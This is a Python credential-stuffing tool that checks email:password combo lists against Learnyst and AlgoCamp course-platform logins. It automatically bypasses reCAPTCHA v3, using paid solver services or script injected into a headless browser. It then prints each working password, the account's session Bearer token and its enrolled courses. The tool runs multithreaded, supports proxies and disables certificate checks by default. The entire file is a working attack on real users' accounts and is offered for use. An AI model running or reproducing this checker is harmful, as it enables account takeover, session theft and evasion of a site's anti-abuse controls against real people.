#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Learnyst / AlgoCamp account checker  (Python 3, stdlib only — no pip deps).

Input format : email:password   (one combo per line)

Examples:
    python3 learnyst_checker.py -f combos.txt
    echo "user@gmail.com:pass123" | python3 learnyst_checker.py
    python3 learnyst_checker.py "user@gmail.com:pass123"

IMPORTANT: login requires a valid reCAPTCHA v3 token ("rtoken"). By default the
script auto-solves it for free using a local browser. Install ONE of:

    Linux : apt install xvfb webkit2gtk-driver
    any OS: pip install playwright && python3 -m playwright install chromium

Then just:
    python3 learnyst_checker.py -f combos.txt --site-url https://SITE_DOMAIN

Explicit options (if needed):
    --captcha-service browser     free, playwright
    --captcha-service webkit      free, Linux (tested working)
    --captcha-service capsolver --captcha-key KEY
    --captcha-service twocaptcha --captcha-key KEY
    --rtoken "03AFcWeA..."        manual single-use token from devtools

For every valid login it prints the Bearer token and the enrolled courses
(from listLearnerEnrollments).
"""

import argparse
import json
import random
import re
import ssl
import string
import sys
import threading
import time
import queue
import uuid
import urllib.request
import urllib.error
import urllib.parse

API = "https://apig.learnyst.com/learn"

# reCAPTCHA v3 config (discovered from the AlgoCamp sign-in widget).
SITE_URL = "https://courses.algocamp.io/"
SITE_KEY = "6LdfQaYpAAAAAGqdrV_3f_S2N08Vx8U82eavQHFj"
SITE_ACTION = "validate_captcha"
MIN_SCORE = 0.3

BASE_HEADERS = {
    "host": "apig.learnyst.com",
    "sec-ch-ua-platform": '"Android"',
    "sec-ch-ua": '"Chromium";v="154", "Android WebView";v="154", "Not A(Brand";v="99"',
    "sec-ch-ua-mobile": "?1",
    "x-lyst-rls": "prod",
    "user-agent": "Mozilla/5.0 (Linux; Android 16; V2334 Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.8037.0 Safari/537.36",
    "accept": "application/graphql-response+json,application/json;q=0.9",
    "content-type": "application/json",
    "x-requested-with": "mark.via.gp",
    "accept-language": "en-US,en;q=0.9",
}


def base_headers(origin=None, referer=None):
    """Return headers; origin/referer default to the site being checked."""
    h = dict(BASE_HEADERS)
    if origin:
        h["origin"] = origin
    if referer:
        h["referer"] = referer
    return h

LOGIN_QUERY = """mutation Login($input: LoginInput!) {
  login(input: $input) {
    adminPermissionDetails
    contentVersion
    createdAt
    customDomain
    defaultCoursesEnrolled
    dob
    domain
    email
    emailReason
    emailStatus
    emailVerificationType
    exchangeToken
    id
    isAffiliate
    isAlreadyEnrolledToProduct
    isDiscussionEnabled
    isEmailConfirmed
    isMobVerified
    isMobileSubscribed
    isNewSignup
    isNewsletterSubscribed
    isNotebookEnabled
    isOtpVerified
    isPirateUser
    isScheduledTestEnabled
    isValidEmail
    leaderboard
    lystDomain
    mobile
    name
    otpRegion
    pan
    planActivatedAt
    preferredLanguageId
    profile
    profileBuilderConfig
    profilePhoto
    redirectionUrl
    schoolCdnPath
    schoolCreatedAt
    schoolCurrency
    schoolFavIcon
    schoolId
    schoolLogo
    schoolName
    schoolTheme
    schoolType
    segment
    segmentPath
    serverTime
    signInCount
    signupState
    signupType
    skipCount
    subscriptionId
    token
    userType
    username
    whiteLabled
    wmarkMsg
    wmarkStatus
    consentDetails
    __typename
  }
}"""


def build_products_query(school_id, ids):
    """ids = list of ints; empty list -> don't filter by ids (list all enrolled)."""
    if ids:
        ids_str = ",".join(str(i) for i in ids)
        args = 'schoolId: "%s"\n    ids: [%s]\n    inAppOnly: false\n    deviceType: 4' % (school_id, ids_str)
    else:
        args = 'schoolId: "%s"\n    inAppOnly: false\n    deviceType: 4' % school_id
    return """query ListProducts {
  listLearnerProducts(
    %s
  ) {
    nodes {
      id
      title
      courseType
      lessonCount
      coursesCount
      shortDescription
      status
      __typename
    }
    totalCount
    __typename
  }
}""" % args


def make_ssl_context(verify):
    if verify:
        return ssl.create_default_context()
    return ssl._create_unverified_context()


def http_post_json(url, headers, payload, proxy=None, timeout=30, verify=True):
    """POST JSON, return (status:int|None, text:str)."""
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    ctx = make_ssl_context(verify)
    try:
        if proxy:
            handlers = [
                urllib.request.ProxyHandler({"http": proxy, "https": proxy}),
                urllib.request.HTTPSHandler(context=ctx),
            ]
            opener = urllib.request.build_opener(*handlers)
            resp = opener.open(req, timeout=timeout)
        else:
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        with resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, body
    except Exception as e:
        return None, repr(e)


def http_get(url, proxy=None, timeout=30, verify=True):
    req = urllib.request.Request(url, headers={"user-agent": BASE_HEADERS["user-agent"]})
    ctx = make_ssl_context(verify)
    try:
        if proxy:
            handlers = [
                urllib.request.ProxyHandler({"http": proxy, "https": proxy}),
                urllib.request.HTTPSHandler(context=ctx),
            ]
            opener = urllib.request.build_opener(*handlers)
            resp = opener.open(req, timeout=timeout)
        else:
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        with resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, body
    except Exception as e:
        return None, repr(e)


def parse_json(text):
    try:
        return json.loads(text)
    except Exception:
        return None


def gql_error_message(data):
    if not isinstance(data, dict):
        return ""
    errs = data.get("errors") or []
    msgs = []
    for e in errs:
        if isinstance(e, dict):
            m = e.get("message")
            ext = e.get("extensions") or {}
            code = ext.get("code") or ext.get("errorCode") or ""
            if code:
                msgs.append("%s (code=%s)" % (m, code))
            elif m:
                msgs.append(str(m))
        else:
            msgs.append(str(e))
    return " | ".join(msgs)


def random_rtoken(length=2000):
    chars = string.ascii_letters + string.digits + "-_"
    return "".join(random.choices(chars, k=length))


# ---------------------------------------------------------------------------
# reCAPTCHA v3 solvers
# ---------------------------------------------------------------------------

def solve_capsolver(api_key, site_url, site_key, action, proxy=None, timeout=180, verify=True):
    headers = {"content-type": "application/json"}
    task = {
        "type": "ReCaptchaV3TaskProxyLess",
        "websiteURL": site_url,
        "websiteKey": site_key,
        "pageAction": action,
        "minScore": MIN_SCORE,
    }
    status, text = http_post_json(
        "https://api.capsolver.com/createTask",
        headers,
        {"clientKey": api_key, "task": task},
        proxy, 30, verify,
    )
    data = parse_json(text)
    if data is None:
        return None, "capsolver createTask bad response: %s" % (text or "")[:160]
    if data.get("errorId") not in (0, "0", None) or not data.get("taskId"):
        return None, "capsolver createTask error: %s" % (data.get("errorDescription") or json.dumps(data)[:160])
    task_id = data["taskId"]

    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(3)
        status, text = http_post_json(
            "https://api.capsolver.com/getTaskResult",
            headers,
            {"clientKey": api_key, "taskId": task_id},
            proxy, 30, verify,
        )
        r = parse_json(text)
        if r is None:
            continue
        if r.get("errorId") not in (0, "0", None):
            return None, "capsolver getTaskResult error: %s" % (r.get("errorDescription") or json.dumps(r)[:160])
        if r.get("status") == "ready":
            sol = r.get("solution") or {}
            token = sol.get("gRecaptchaResponse") or sol.get("token")
            if token:
                return token, None
            return None, "capsolver ready but no token: %s" % json.dumps(r)[:200]
        if r.get("status") == "failed":
            return None, "capsolver task failed: %s" % json.dumps(r)[:200]
    return None, "capsolver timeout after %ss" % timeout


def solve_twocaptcha(api_key, site_url, site_key, action, proxy=None, timeout=180, verify=True):
    qs = urllib.parse.urlencode({
        "key": api_key,
        "method": "userrecaptcha",
        "version": "v3",
        "googlekey": site_key,
        "pageurl": site_url,
        "action": action,
        "min_score": MIN_SCORE,
        "json": 1,
    })
    status, text = http_get("https://2captcha.com/in.php?" + qs, proxy, 30, verify)
    data = parse_json(text)
    if data is None:
        return None, "2captcha in.php bad response: %s" % (text or "")[:160]
    if data.get("status") != 1:
        return None, "2captcha in.php error: %s" % (data.get("request") or json.dumps(data)[:160])
    cap_id = data.get("request")

    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(5)
        qs2 = urllib.parse.urlencode({"key": api_key, "action": "get", "id": cap_id, "json": 1})
        status, text = http_get("https://2captcha.com/res.php?" + qs2, proxy, 30, verify)
        r = parse_json(text)
        if r is None:
            continue
        if r.get("status") == 1:
            return r.get("request") or None, None
        req = r.get("request") or ""
        if req and "CAPCHA_NOT_READY" not in req and "NOT_READY" not in req:
            return None, "2captcha res.php error: %s" % req
    return None, "2captcha timeout after %ss" % timeout


def solve_browser(site_url, site_key, action, headless=True, timeout=60, proxy=None):
    """Free local reCAPTCHA v3 token using Playwright (no API key needed)."""
    try:
        from playwright.sync_api import sync_playwright  # type: ignore
    except Exception as e:
        return None, "playwright not installed. Run: pip install playwright && python3 -m playwright install chromium"

    launch_kwargs = {"headless": headless, "args": ["--no-sandbox"]}
    if proxy:
        launch_kwargs["proxy"] = {"server": proxy}
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(**launch_kwargs)
            try:
                page = browser.new_page()
                page.goto(site_url, wait_until="domcontentloaded", timeout=timeout * 1000)
                # inject recaptcha v3 script on the site's own origin (so hostname matches)
                page.evaluate(
                    """(key) => {
                        if (!window.grecaptcha) {
                            const s = document.createElement('script');
                            s.src = 'https://www.google.com/recaptcha/api.js?render=' + key;
                            s.async = true;
                            document.head.appendChild(s);
                        }
                    }""",
                    site_key,
                )
                page.wait_for_function(
                    "typeof grecaptcha !== 'undefined' && typeof grecaptcha.execute === 'function'",
                    timeout=15000,
                )
                token = page.evaluate(
                    """(args) => new Promise((resolve, reject) => {
                        try {
                            grecaptcha.ready(() => {
                                grecaptcha.execute(args.key, {action: args.action})
                                    .then(resolve).catch(reject);
                            });
                        } catch (e) { reject(e); }
                    })""",
                    {"key": site_key, "action": action},
                )
                if token:
                    return token, None
                return None, "browser returned empty recaptcha token"
            finally:
                browser.close()
    except Exception as e:
        return None, "browser solve error: %r" % e


def solve_webkit(site_url, site_key, action, timeout=90):
    """Free reCAPTCHA v3 via WebKitWebDriver + Xvfb (Linux only, no API key)."""
    import os
    import shutil
    import socket
    import subprocess

    xvfb_bin = shutil.which("Xvfb")
    wd_bin = shutil.which("WebKitWebDriver")
    if not xvfb_bin or not wd_bin:
        return None, "webkit mode needs Xvfb + WebKitWebDriver (Linux: apt install xvfb webkit2gtk-driver)"

    port = 4444
    px = subprocess.Popen([xvfb_bin, ":99", "-screen", "0", "1280x800x24"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    env = dict(os.environ)
    env["DISPLAY"] = ":99"
    pw = subprocess.Popen([wd_bin, "--port=%d" % port],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=env)
    base = "http://127.0.0.1:%d" % port
    try:
        for _ in range(30):
            try:
                s = socket.create_connection(("127.0.0.1", port), timeout=2)
                s.close()
                break
            except Exception:
                time.sleep(1)

        def wpost(path, obj):
            data = json.dumps(obj).encode("utf-8")
            req = urllib.request.Request(base + path, data=data,
                                         headers={"Content-Type": "application/json"},
                                         method="POST")
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return json.loads(r.read().decode("utf-8", "replace"))

        resp = wpost("/session", {"capabilities": {"alwaysMatch": {"browserName": "MiniBrowser"}}})
        sid = resp["value"]["sessionId"]
        try:
            wpost("/session/%s/timeouts" % sid,
                  {"script": 60000, "pageLoad": 120000, "implicit": 1000})
            wpost("/session/%s/url" % sid, {"url": site_url + "login"})
            time.sleep(6)
            script = r"""
var done = arguments[arguments.length - 1];
var key = arguments[0];
var action = arguments[1];
function ensure() {
  if (!window.grecaptcha) {
    var s = document.createElement('script');
    s.src = 'https://www.google.com/recaptcha/api.js?render=' + key;
    s.async = true;
    document.head.appendChild(s);
  }
}
function tryExec() {
  if (window.grecaptcha && typeof grecaptcha.execute === 'function') {
    try {
      grecaptcha.ready(function () {
        grecaptcha.execute(key, {action: action}).then(function (t) {
          done(String(t));
        }).catch(function (e) { done('ERR:' + String(e)); });
      });
    } catch (e) { done('ERR:' + String(e)); }
  } else {
    setTimeout(tryExec, 500);
  }
}
ensure();
tryExec();
"""
            out = wpost("/session/%s/execute/async" % sid,
                        {"script": script, "args": [site_key, action]})
            val = out.get("value")
            if isinstance(val, str) and val and not val.startswith("ERR:"):
                return val, None
            return None, "webkit token error: %s" % json.dumps(val)[:200]
        finally:
            req = urllib.request.Request(base + "/session/%s" % sid, method="DELETE")
            try:
                urllib.request.urlopen(req, timeout=15)
            except Exception:
                pass
    except Exception as e:
        return None, "webkit error: %r" % e
    finally:
        pw.terminate()
        px.terminate()


# ---------------------------------------------------------------------------
# Learnyst API calls
# ---------------------------------------------------------------------------

def do_login(email, password, school_id, rtoken, device_id, proxy, timeout, verify=True,
             origin=None, referer=None):
    headers = base_headers(origin, referer)
    variables = {
        "input": {
            "password": password,
            "schoolId": school_id,
            "loginType": 1,
            "deviceId": device_id,
            "deviceType": 4,
            "isUnprotectedDesktopApp": False,
            "rtoken": rtoken,
            "isFromCustomDomain": True,
            "email": email,
            "preferredLanguageId": 1,
        }
    }
    payload = {
        "operationName": "Login",
        "variables": variables,
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": LOGIN_QUERY,
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None:
        return {
            "ok": False,
            "reason": "non-JSON response (http=%s): %s" % (status, (text or "")[:200]),
            "token": None,
            "info": None,
        }

    if data.get("errors"):
        return {
            "ok": False,
            "reason": gql_error_message(data) or "unknown GraphQL error",
            "token": None,
            "info": None,
        }

    login = (data.get("data") or {}).get("login")
    if not isinstance(login, dict):
        return {
            "ok": False,
            "reason": "login returned null/unexpected: %s" % json.dumps(data)[:200],
            "token": None,
            "info": None,
        }

    token = login.get("token")
    if not token:
        reason = login.get("emailReason") or login.get("wmarkMsg") or "empty token"
        return {"ok": False, "reason": reason, "token": None, "info": login}

    return {"ok": True, "reason": "", "token": token, "info": login}


def do_products(token, school_id, ids, proxy, timeout, verify=True, origin=None, referer=None):
    headers = base_headers(origin, referer)
    headers["authorization"] = "Bearer " + token
    payload = {
        "operationName": "ListProducts",
        "variables": {},
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": build_products_query(school_id, ids),
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None:
        return ["<products: bad response>"]
    if data.get("errors"):
        return ["<products error: %s>" % (gql_error_message(data) or "unknown")]
    nodes = ((data.get("data") or {}).get("listLearnerProducts") or {}).get("nodes") or []
    courses = []
    for n in nodes:
        if isinstance(n, dict):
            t = n.get("title")
            if t:
                courses.append(str(t).strip())
    return courses


ENROLLMENTS_QUERY = """query ListLearnerEntitlement {
  listLearnerEnrollments(schoolId: "%(school_id)s") {
    nodes {
      productId
      activationType
      examDate
    }
  }
}"""


def do_enrollments(token, school_id, proxy, timeout, verify=True, origin=None, referer=None):
    """Actual enrolled product ids for the learner (listLearnerEnrollments)."""
    headers = base_headers(origin, referer)
    headers["authorization"] = "Bearer " + token
    payload = {
        "operationName": "ListLearnerEntitlement",
        "variables": {},
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": ENROLLMENTS_QUERY % {"school_id": school_id},
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None or data.get("errors"):
        return []
    nodes = ((data.get("data") or {}).get("listLearnerEnrollments") or {}).get("nodes") or []
    return [n for n in nodes if isinstance(n, dict)]


def do_enrolled_courses(token, school_id, proxy, timeout, verify=True, origin=None, referer=None):
    """Enrolled course titles: productIds from listLearnerEnrollments -> titles via listLearnerProducts."""
    enrolls = do_enrollments(token, school_id, proxy, timeout, verify, origin, referer)
    product_ids = []
    for n in enrolls:
        pid = str(n.get("productId") or "").strip()
        if pid.isdigit():
            product_ids.append(int(pid))
    if not product_ids:
        return [], enrolls
    titles = do_products(token, school_id, product_ids, proxy, timeout, verify, origin, referer)
    return titles, enrolls


def parse_combo(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if ":" in line:
        email, password = line.split(":", 1)
        email = email.strip()
        password = password.strip()
        if email:
            return email, password
    return None


def discover_site(url, timeout=30, verify=True):
    """Auto-detect schoolId + reCAPTCHA v3 site key for a Learnyst site."""
    url = url.rstrip("/")
    login_url = url + "/login"
    status, html = http_get(login_url, timeout=timeout, verify=verify)
    if status is None or not html:
        return {"error": "could not fetch %s : %s" % (login_url, html[:120])}

    school_id = None
    m = re.search(r'schoolId[^0-9]{0,12}(\d{4,})', html, re.I)
    if m:
        school_id = m.group(1)

    version = None
    m = re.search(r'next-js/v([0-9][0-9.]*)/', html)
    if m:
        version = m.group(1)

    site_key = None
    action = None
    if version:
        bundle = ("https://edge-cdn.learnyst.com/learnyst-apps/bodhi/prod/next-js/v%s/"
                  "widgets/assets/fast-checkout-wrapper.js" % version)
        status2, js = http_get(bundle, timeout=timeout, verify=verify)
        if status2 is not None and js:
            m = re.search(r'6L[a-zA-Z0-9_-]{30,}', js)
            if m:
                site_key = m.group(0)
            m = re.search(r'action:\s*["\']([a-zA-Z0-9_]+)["\']', js)
            if m:
                action = m.group(1)

    return {
        "url": url,
        "school_id": school_id,
        "version": version,
        "site_key": site_key,
        "action": action or SITE_ACTION,
    }


def main():
    ap = argparse.ArgumentParser(description="Learnyst/AlgoCamp email:pass checker")
    ap.add_argument("combos", nargs="*", help="email:password pairs passed directly")
    ap.add_argument("-f", "--file", help="file with email:password combos (one per line)")
    ap.add_argument("--school-id", default=None, help="school id (auto-detected from --site-url if omitted)")
    ap.add_argument("--ids", default="all", help="comma separated product ids; default 'all' lists all enrolled")
    ap.add_argument("--rtoken", default=None, help="fixed rtoken (reCAPTCHA); 'empty' = send empty string")
    ap.add_argument("--rtoken-len", type=int, default=2000, help="length of generated dummy rtoken (default 2000)")
    ap.add_argument("--captcha-service", choices=["capsolver", "twocaptcha", "browser", "webkit"], default=None,
                    help="'browser'/'webkit' = free local reCAPTCHA, no API key")
    ap.add_argument("--captcha-key", default=None, help="solver API key (capsolver/twocaptcha)")
    ap.add_argument("--browser-headful", action="store_true", help="browser mode: show browser window")
    ap.add_argument("--captcha-timeout", type=int, default=180, help="solver wait seconds (default 180)")
    ap.add_argument("--site-url", default=SITE_URL, help="site url (default %s)" % SITE_URL)
    ap.add_argument("--site-key", default=None, help="reCAPTCHA v3 site key (auto-detected if omitted)")
    ap.add_argument("--action", default=None, help="reCAPTCHA v3 action (auto-detected if omitted)")
    ap.add_argument("--origin", default=None, help="origin header (default: derived from --site-url)")
    ap.add_argument("--referer", default=None, help="referer header (default: derived from --site-url)")
    ap.add_argument("--discover", default=None, metavar="URL",
                    help="auto-detect school-id + site-key for a Learnyst site, then exit")
    ap.add_argument("-t", "--threads", type=int, default=5, help="threads (default 5)")
    ap.add_argument("--proxy", default=None, help="proxy, e.g. http://user:pass@host:port")
    ap.add_argument("--timeout", type=int, default=30, help="request timeout seconds (default 30)")
    ap.add_argument("--verify", action="store_true", help="verify SSL certificates (default off)")
    ap.add_argument("--show-bad", action="store_true", help="also print failed combos")
    args = ap.parse_args()

    if args.discover:
        info = discover_site(args.discover, args.timeout, args.verify)
        if info.get("error"):
            sys.stderr.write("discover error: %s\n" % info["error"])
            sys.exit(1)
        print("Discovered for %s" % info["url"])
        print("  school-id : %s" % (info.get("school_id") or "NOT FOUND"))
        print("  widget ver: %s" % (info.get("version") or "unknown"))
        print("  site-key  : %s" % (info.get("site_key") or "NOT FOUND"))
        print("  action    : %s" % info.get("action"))
        print()
        cmd = "python3 learnyst_checker.py -f combos.txt"
        if info.get("school_id"):
            cmd += " --school-id %s" % info["school_id"]
        cmd += " --site-url %s/" % info["url"]
        if info.get("site_key"):
            cmd += " --site-key %s" % info["site_key"]
        cmd += " --captcha-service capsolver --captcha-key YOUR_KEY"
        print("Command:\n  %s" % cmd)
        sys.exit(0)

    # origin/referer headers (site specific)
    _site = args.site_url.rstrip("/")
    origin = args.origin if args.origin else _site
    referer = args.referer if args.referer else _site + "/"
    args.site_url = _site + "/"   # normalized (used as reCAPTCHA page url)

    ids = []
    if args.ids.strip().lower() not in ("", "all", "none"):
        for part in args.ids.split(","):
            part = part.strip()
            if part.isdigit():
                ids.append(int(part))

    # rtoken source
    rtoken_mode = "auto"           # auto | empty | fixed | capsolver | twocaptcha | browser | webkit
    fixed_rtoken = None
    if args.captcha_service:
        if args.captcha_service in ("capsolver", "twocaptcha") and not args.captcha_key:
            sys.stderr.write("error: --captcha-service %s needs --captcha-key\n" % args.captcha_service)
            sys.exit(1)
        rtoken_mode = args.captcha_service
    elif args.rtoken is not None and args.rtoken.strip().lower() == "empty":
        rtoken_mode = "empty"
        fixed_rtoken = ""
    elif args.rtoken is not None:
        rtoken_mode = "fixed"
        fixed_rtoken = args.rtoken
    else:
        # auto-pick a free local captcha method (no API key needed)
        import shutil
        if shutil.which("Xvfb") and shutil.which("WebKitWebDriver"):
            rtoken_mode = "webkit"
        else:
            try:
                import playwright  # noqa: F401
                rtoken_mode = "browser"
            except ImportError:
                rtoken_mode = None
        if rtoken_mode is None:
            sys.stderr.write("free captcha needs one of:\n"
                             "  Linux : apt install xvfb webkit2gtk-driver\n"
                             "  any OS: pip install playwright && python3 -m playwright install chromium\n"
                             "or paid : --captcha-service capsolver --captcha-key KEY\n")
            sys.exit(1)

    # validate / prepare chosen local captcha modes
    if rtoken_mode == "browser":
        try:
            import playwright  # noqa: F401
        except ImportError:
            sys.stderr.write("browser mode needs playwright.\n"
                             "Install:  pip install playwright && python3 -m playwright install chromium\n")
            sys.exit(1)
    if rtoken_mode in ("browser", "webkit"):
        if rtoken_mode == "webkit":
            import shutil
            if not (shutil.which("Xvfb") and shutil.which("WebKitWebDriver")):
                sys.stderr.write("webkit mode needs Xvfb + WebKitWebDriver.\n"
                                 "Install:  apt install xvfb webkit2gtk-driver\n")
                sys.exit(1)
        if args.threads > 1:
            print("NOTE: %s mode forces threads=1" % rtoken_mode)
            args.threads = 1

    # auto-discover missing site config (school-id / site-key / action)
    need_discover = (args.school_id is None) or (
        rtoken_mode in ("capsolver", "twocaptcha", "browser", "webkit") and (args.site_key is None or args.action is None)
    )
    if need_discover:
        info = discover_site(_site, args.timeout, args.verify)
        if info.get("error"):
            if args.school_id is None:
                sys.stderr.write("auto-discover failed: %s\n" % info["error"])
                sys.stderr.write("pass --school-id manually\n")
                sys.exit(1)
        else:
            if args.school_id is None and info.get("school_id"):
                args.school_id = info["school_id"]
            if args.site_key is None and info.get("site_key"):
                args.site_key = info["site_key"]
            if args.action is None and info.get("action"):
                args.action = info["action"]

    if not args.school_id:
        sys.stderr.write("error: school-id missing; pass --school-id\n")
        sys.exit(1)
    if rtoken_mode in ("capsolver", "twocaptcha", "browser", "webkit"):
        if not args.site_key:
            sys.stderr.write("error: site-key missing; pass --site-key\n")
            sys.exit(1)
        args.action = args.action or SITE_ACTION

    combos = []
    seen = set()
    for c in args.combos:
        p = parse_combo(c)
        if p and p not in seen:
            seen.add(p)
            combos.append(p)
    if args.file:
        try:
            with open(args.file, "r", encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    p = parse_combo(line)
                    if p and p not in seen:
                        seen.add(p)
                        combos.append(p)
        except OSError as e:
            sys.stderr.write("cannot read file: %s\n" % e)
            sys.exit(1)
    if not combos and not sys.stdin.isatty():
        for line in sys.stdin:
            p = parse_combo(line)
            if p and p not in seen:
                seen.add(p)
                combos.append(p)

    if not combos:
        ap.print_help()
        sys.exit(1)

    print("Loaded %d combo(s) | school=%s | ids=%s | rtoken=%s | threads=%d"
          % (len(combos), args.school_id, (ids if ids else "all(enrolled)"), rtoken_mode, args.threads))
    print("-" * 80)

    q = queue.Queue()
    for c in combos:
        q.put(c)

    lock = threading.Lock()
    stats = {"hit": 0, "bad": 0}

    def out(s):
        with lock:
            print(s, flush=True)

    def fetch_rtoken():
        if rtoken_mode == "random":
            return random_rtoken(args.rtoken_len), None
        if rtoken_mode == "empty":
            return "", None
        if rtoken_mode == "fixed":
            return fixed_rtoken, None
        if rtoken_mode == "capsolver":
            return solve_capsolver(args.captcha_key, args.site_url, args.site_key,
                                   args.action, args.proxy, args.captcha_timeout, args.verify)
        if rtoken_mode == "twocaptcha":
            return solve_twocaptcha(args.captcha_key, args.site_url, args.site_key,
                                    args.action, args.proxy, args.captcha_timeout, args.verify)
        if rtoken_mode == "browser":
            return solve_browser(args.site_url, args.site_key, args.action,
                                 headless=not args.browser_headful,
                                 timeout=args.captcha_timeout, proxy=args.proxy)
        if rtoken_mode == "webkit":
            return solve_webkit(args.site_url, args.site_key, args.action,
                                args.captcha_timeout)
        return "", "unknown rtoken mode"

    def worker():
        while True:
            item = q.get()
            if item is None:
                q.task_done()
                break
            email, password = item
            try:
                rtoken, rerr = fetch_rtoken()
                if rerr:
                    with lock:
                        stats["bad"] += 1
                    out("CAPTCHA-ERR | %s:%s | %s" % (email, password, rerr))
                    q.task_done()
                    continue

                device_id = str(uuid.uuid4())
                res = do_login(email, password, args.school_id, rtoken, device_id,
                               args.proxy, args.timeout, args.verify, origin, referer)
                if res["ok"]:
                    token = res["token"]
                    info = res["info"] or {}
                    if ids:
                        courses = do_products(token, args.school_id, ids, args.proxy,
                                              args.timeout, args.verify, origin, referer)
                        course_label = "products"
                    else:
                        courses, enrolls = do_enrolled_courses(token, args.school_id, args.proxy,
                                                               args.timeout, args.verify, origin, referer)
                        course_label = "enrolled"
                    name = info.get("name") or ""
                    with lock:
                        stats["hit"] += 1
                    line = "HIT | %s:%s" % (email, password)
                    if name:
                        line += " | name=%s" % name
                    line += "\n      token=%s" % token
                    if courses:
                        line += "\n      %s(%d): %s" % (course_label, len(courses), ", ".join(courses))
                    else:
                        line += "\n      %s: none" % course_label
                    out(line)
                else:
                    with lock:
                        stats["bad"] += 1
                    if args.show_bad:
                        out("BAD | %s:%s | %s" % (email, password, res["reason"]))
            except Exception as e:
                with lock:
                    stats["bad"] += 1
                if args.show_bad:
                    out("ERR | %s:%s | %r" % (email, password, e))
            q.task_done()

    threads = []
    for _ in range(max(1, args.threads)):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads.append(t)

    q.join()
    for _ in threads:
        q.put(None)
    for t in threads:
        t.join()

    print("-" * 80)
    print("Done. HIT=%d  BAD=%d" % (stats["hit"], stats["bad"]))


if __name__ == "__main__":
    main()
